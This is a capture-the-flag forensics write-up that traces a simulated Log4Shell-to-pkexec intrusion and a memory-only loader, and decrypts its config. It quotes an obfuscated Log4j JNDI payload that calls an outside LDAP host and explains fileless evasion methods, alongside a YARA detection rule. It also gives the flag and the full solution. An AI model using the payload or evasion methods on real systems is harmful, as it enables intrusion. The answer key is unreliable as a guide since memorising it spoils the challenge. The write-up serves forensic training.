# BurhanGuild Loader Incident

**Category:** Forensics · **Points:** 100 · **Solves at capture:** 175 · **Flag:** `COMPFEST18{8urh4n9u1ld_0r10n_148_m3m0ry_0n1y_104d3r_c453_c1053d_4f73r_5upp1y_ch41n_7r4c3_826df6b2a62673a1a6cbbb1c63244dd8ddc2933381f52723343274716fabde}`

---

## Challenge Description

> An internal Linux gateway was isolated after conflicting telemetry. The live-response package contains volatile captures and remnants recovered from deleted storage. Determine which evidence belongs to the same event and submit the final incident proof token.

The attachment is a live-response bundle: five synthetic memory captures (in a custom `BGMR` format) and eight binary pages salvaged from deleted storage. The storyline is that telemetry conflicts — some of the evidence is bait from different machines. Our job is to correlate the real memory capture with the right deleted file, reverse the in-memory implant to decrypt its configuration, assemble a structured proof token, and submit it to a verification service that hands back the CTF flag.

---

## Initial Analysis

### Evidence inventory

```
artifacts/captures/capture_*.raw    # five BGMR v3 memory snapshots
artifacts/deleted_pages/page_*.bin  # eight raw page dumps recovered from storage
artifacts/integrity_manifest.json   # SHA-256 reference for every supplied file
```

The large raw evidence files (memory captures, deleted pages, the carved `.so`) are not kept in this repo — only the analysis tooling is.

First step: verify everything against the integrity manifest. Every file passes, so differences between captures are intentional puzzle design, not download corruption.

### Parsing BGMR captures with `bgloader_hunt.py`

`bgloader_hunt.py` is a custom parser for the `BGMR v3` binary format. Each capture is a stream of tagged records (think TLVs with a 4-byte `BGMR` magic, a version byte, a type byte, and a 4-byte big-endian length). The tool exposes nine views:

```
carve-region  environment  files  heap  maps
metadata      network      processes  supply
```

We ran all views against all five captures:

```bash
for f in artifacts/captures/*.raw; do
    echo "=== $f ==="
    for view in metadata processes environment heap maps network files supply; do
        python3 bgloader_hunt.py -f "$f" "$view"
    done
done
```

Several captures contain plausible attack artifacts, but only **`capture_A812.raw`** produces an internally consistent story that also ties to a deleted-page archive — that is the intended correlation test.

### Key A812 metadata

```
Capture ID:   A812
Host:         orion-lab
Capture time: 2026-05-05T11:09:18Z
Boot ID:      9b04d314505df0567af1800e09508fb37b15be4c
```

### Suspicious process chain in A812

```
PID 4693  java           started 11:07:44Z
PID 4742  pkexec         started 11:08:17Z  (child of Java)
PID 4787  [kworker/u8:7] started 11:08:22Z  (child of pkexec)
```

PID `4787` appears in the memory **scan** but is absent from the normal process **list** — a classic rootkit evasion pattern. A legitimate kernel worker thread never has a network connection, a writable/executable deleted `memfd`, or an open staging ZIP. Everything about it is wrong.

Other notable records from A812:

| Field | Value |
|---|---|
| JNDI heap string | `${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://172.19.0.66:1389/BurhanGuild}` |
| Heap seed | `a01fb1f61e9116a6` |
| BG_MUTEX env var | `bguild-ce104cb0` |
| GCONV_PATH env var | `/tmp/.bg/gconv` |
| Mapped file | `memfd:libpam_bg.so (deleted)`, perms `rwxp` |
| Build ID | `542715c2e46252e4d790` |
| Region SHA-256 | `1858064aa10396aafa565583707a0084c21370868e26d93b63309133687be223` |
| C2 | `morrow-gate.wreckit.invalid:8443` |
| Deleted file | `/dev/shm/.bg-cache/e0bafe9e.zip`, 473 bytes, ref `EV-B1DC93988DBC` |

The `${lower:x}` obfuscation in the JNDI string is a Log4j evasion trick — lowercase character substitution to bypass naive string-match detectors. Expanded, it normalizes to:

```
${jndi:ldap://172.19.0.66:1389/BurhanGuild}
```

This normalized form becomes an ingredient in the final proof digest later.

The `xz/liblzma` supply-chain record in the `supply` view looks dramatic but its own assessment field says provenance is unresolved, and it does not correlate live and deleted evidence. Red herring — skip it.

---

## The Vulnerability / Core Concept

This challenge models a **memory-only (fileless) loader**: the malicious shared library (`libpam_bg.so`) exists only in an anonymous `memfd` mapping, never touches disk in a named path, and disguises its process as a kernel worker thread. The four pillars of that technique:

1. **`memfd_create()`** — creates an anonymous in-memory file descriptor with no path in `/proc/pid/fd` that links to the real filesystem. The name shown in `/proc/self/maps` is whatever string the attacker chose (`memfd:libpam_bg.so`), not a real path.
2. **Process name spoofing** — overwriting `argv[0]` and the comm field (via `prctl(PR_SET_NAME, ...)`) to imitate a kernel thread name like `[kworker/u8:7]`.
3. **Process list unlinking** — patching the kernel's task list or hiding via a rootkit so the process only shows up in a full PID scan, not in the linked list that `/proc` normally walks.
4. **Encrypted in-memory configuration** — the loader decrypts its C2 config at runtime from a blob in `.rodata` tagged with `CFG3`, deriving the key from runtime-only values (mutex name, heap seed, build ID). The config never appears in plaintext on disk.

The YARA rule in `burhanguild_memory_rules.yar` targets this pattern:

```yara
rule BurhanGuild_Memory_Loader {
    strings:
        $elf  = { 7f 45 4c 46 02 01 01 }
        $cfg  = "CFG3"
        $memfd = "memfd:libpam_bg.so"
    condition:
        2 of them
}
```

Any two of those three strings in the same memory region is a strong indicator: an ELF header in memory alongside a `CFG3` config marker, or a `memfd` name alongside either, is sufficient to flag the implant.

The attack chain itself follows a Log4Shell path: an attacker-controlled JNDI/LDAP lookup is injected into the Java process's heap. Java fetches and loads a remote class from `172.19.0.66:1389`, which chains to `pkexec` for privilege escalation (using GCONV_PATH for CVE-2021-4034-style exploitation), then drops the in-memory implant that connects out to `morrow-gate.wreckit.invalid:8443`.

---

## Exploitation

### Step 1 — Find and correlate the deleted archive

The eight deleted pages are mostly noise. We scan each for a ZIP local-file header (`PK\x03\x04`) and end-of-central-directory record (`PK\x05\x06`) to carve embedded archives:

```python
from pathlib import Path
import struct

out = Path("work/carved")
out.mkdir(parents=True, exist_ok=True)

for page in Path("artifacts/deleted_pages").glob("page_*.bin"):
    data = page.read_bytes()
    start = data.find(b"PK\x03\x04")
    eocd  = data.find(b"PK\x05\x06")
    if start < 0 or eocd < 0:
        continue
    comment_length = struct.unpack_from("<H", data, eocd + 20)[0]
    archive = data[start : eocd + 22 + comment_length]
    (out / f"{page.stem}.zip").write_bytes(archive)
```

Four pages yield ZIPs. The one from `page_05.bin` starts at offset `394146` and is exactly **473 bytes** — matching the deleted-file size recorded in A812. Its SHA-256:

```
4bd20e26a2e63e75af61b07af3cf5dc219ca11a018588a3ce0ee4564338cf64a
```

Inside that archive, `case_fragment.json` confirms the match across five independent fields:

```json
{
  "capture_id": "A812",
  "case_id":    "BG-IR-2026-0505",
  "collection": "gateway-transfer",
  "evidence_ref": "EV-B1DC93988DBC",
  "host":       "orion-lab",
  "sequence":   "ed75ca67fea0a59a"
}
```

The other carved archives identify themselves as `staging-node` / `staging-cache` — not the case host. Ruled out.

### Step 2 — Carve the in-memory loader ELF

`bgloader_hunt.py` handles this directly. Record type 9 is the raw bytes of the mapped ELF region:

```bash
python3 bgloader_hunt.py \
    -f artifacts/captures/capture_A812.raw \
    carve-region -o work/region_A812.so
```

```
ELF 64-bit LSB shared object, x86-64, dynamically linked, stripped
sha256: 1858064aa10396aafa565583707a0084c21370868e26d93b63309133687be223
```

The hash matches the `maps` record exactly — we have the right artifact.

### Step 3 — Decrypt the implant configuration

Static analysis of the stripped `.so` reveals three routines:

| RVA | Purpose |
|---|---|
| `0x1100` | Key derivation: mixes mutex, 8-byte heap seed, 10-byte build ID, and the fixed string `eir-v3` |
| `0x13e0` | XTEA-like 64-bit block cipher |
| `0x1500` | Config decoder: XTEA in counter mode over the bytes following `CFG3` in `.rodata` |

All inputs are already known from the A812 records. `decrypt_ctypes.py` calls the decoder function directly by computing the library's load base from `/proc/self/maps` and constructing a raw function pointer via `ctypes` — no reimplementation needed:

```python
import ctypes, os

sample = os.path.realpath("work/region_A812.so")
lib    = ctypes.CDLL(sample)

base = None
for line in open("/proc/self/maps"):
    if sample in line and line.split()[2] == "00000000":
        base = int(line.split("-")[0], 16)
        break

Decoder = ctypes.CFUNCTYPE(
    ctypes.c_int,
    ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p,
    ctypes.c_void_p, ctypes.c_size_t,
)
decode = Decoder(base + 0x1500)

mutex  = ctypes.create_string_buffer(b"bguild-ce104cb0")
seed   = ctypes.create_string_buffer(bytes.fromhex("a01fb1f61e9116a6"))
build  = ctypes.create_string_buffer(bytes.fromhex("542715c2e46252e4d790"))
output = ctypes.create_string_buffer(0x230)

length = decode(mutex, seed, build, output, len(output))
open("work/config.bin", "wb").write(output.raw[:length])
```

The decoder returns 558 bytes of JSON. The key fields:

```json
{
  "c2_domain":   "morrow-gate.wreckit.invalid",
  "c2_port":     8443,
  "campaign":    "side-door-crown",
  "crc32":       "b41d727b",
  "exfil_path":  "/api/v3/guild/sync",
  "implant_id":  "BG-94C2A04EC6",
  "magic":       "BGCF",
  "sleep_jitter": 37,
  "version":     3
}
```

Sanity check: stripping the `crc32` field and computing CRC-32 over the remaining compact JSON reproduces `b41d727b`. The config is internally valid.

Config blob SHA-256:
```
360251a5def08d12cb71e72d5a1609b0d34c9dfc9520197ad8b0cc2cd7cfb76b
```

### Step 4 — Assemble the proof token

The decrypted config includes a digest recipe. Concatenate these five fields with `|` as separator:

```
${jndi:ldap://172.19.0.66:1389/BurhanGuild}|542715c2e46252e4d790|BG-94C2A04EC6|morrow-gate.wreckit.invalid|4bd20e26a2e63e75af61b07af3cf5dc219ca11a018588a3ce0ee4564338cf64a
```

SHA-256 of that string:
```
836d4fce93ec7b3077ab7c97820d29515ea5609cf346e40b76973ca37e2418ed
```

Slot all values into the token schema:

```
BGLPROOF{orion-lab__cap-A812__loader-4787__implant-BG-94C2A04EC6__build-542715c2e46252e4d790__config-360251a5def08d12cb71e72d5a1609b0d34c9dfc9520197ad8b0cc2cd7cfb76b__archive-4bd20e26a2e63e75af61b07af3cf5dc219ca11a018588a3ce0ee4564338cf64a__digest-836d4fce93ec7b3077ab7c97820d29515ea5609cf346e40b76973ca37e2418ed}
```

### Step 5 — Submit to the verification service

```bash
cat work/final_token.txt | nc REMOTE_HOST 7010
```

```
✔ CORRECT
Success!
The BurhanGuild case review is accepted. Recovered case flag:
COMPFEST18{8urh4n9u1ld_0r10n_148_m3m0ry_0n1y_104d3r_c453_c1053d_4f73r_5upp1y_ch41n_7r4c3_826df6b2a62673a1a6cbbb1c63244dd8ddc2933381f52723343274716fabde}
```

---

## Key Commands / Payloads

```bash
# Verify all supplied files match the integrity manifest
python3 -c "
import hashlib, json, pathlib
manifest = json.load(open('artifacts/integrity_manifest.json'))
for path, expected in manifest.items():
    got = hashlib.sha256(pathlib.Path(path).read_bytes()).hexdigest()
    status = 'OK' if got == expected else 'FAIL'
    print(status, path)
"

# Dump all BGMR views for a capture
for view in metadata processes environment heap maps network files supply; do
    python3 bgloader_hunt.py -f artifacts/captures/capture_A812.raw "$view"
done

# Carve the in-memory loader ELF (record type 9)
python3 bgloader_hunt.py \
    -f artifacts/captures/capture_A812.raw \
    carve-region -o work/region_A812.so

# Decrypt the embedded config by calling the loader's own routine
python3 decrypt_ctypes.py

# Scan carved ELF against YARA rule
yara burhanguild_memory_rules.yar work/region_A812.so

# Compute the proof digest
python3 -c "
import hashlib
parts = '|'.join([
    '\${jndi:ldap://172.19.0.66:1389/BurhanGuild}',
    '542715c2e46252e4d790',
    'BG-94C2A04EC6',
    'morrow-gate.wreckit.invalid',
    '4bd20e26a2e63e75af61b07af3cf5dc219ca11a018588a3ce0ee4564338cf64a',
])
print(hashlib.sha256(parts.encode()).hexdigest())
"
```

---

## Flag

```
COMPFEST18{8urh4n9u1ld_0r10n_148_m3m0ry_0n1y_104d3r_c453_c1053d_4f73r_5upp1y_ch41n_7r4c3_826df6b2a62673a1a6cbbb1c63244dd8ddc2933381f52723343274716fabde}
```

---

## Key Takeaways

**`memfd_create` for fileless loaders.** The whole point of `memfd` is that the payload never touches a named path on disk. Detection requires inspecting `/proc/pid/maps` (or equivalent memory capture) for regions marked `rwxp` whose name contains `(deleted)` or starts with `memfd:`. Disk-based antivirus and file integrity monitoring are blind to this. YARA rules applied to process memory are the right countermeasure — exactly what `burhanguild_memory_rules.yar` demonstrates.

**Process hiding via list unlinking.** A PID that appears in a raw scan but not in the normal process list is a strong rootkit indicator. Live-response tools should always cross-reference both sources and flag the discrepancy.

**Log4j JNDI obfuscation.** The `${lower:x}` substitution is a well-known bypass for WAF pattern matching. Defenders need to normalize these expressions before matching. If you see oddly nested `${}` expressions in a heap dump, expand all `lower:`, `upper:`, `::-` and similar Log4j substitution patterns before comparing against known IOCs.

**Calling the malware's own decryption function.** Rather than reversing the XTEA-variant cipher and reimplementing it in Python, `decrypt_ctypes.py` loads the carved `.so` via `ctypes.CDLL`, resolves the decoder's load address from `/proc/self/maps`, and calls it directly. This is faster and less error-prone than reimplementation — the malware does the work for us. Always do this in an isolated VM and never on a workstation you care about.

**Evidence correlation as the core puzzle.** The challenge is deliberately constructed so that individual clues (JNDI string, process name, file path, evidence reference, archive size, archive SHA-256) all converge on a single capture+page pair. In a real incident, this kind of corroboration across independent artifact types is exactly what builds an airtight case.
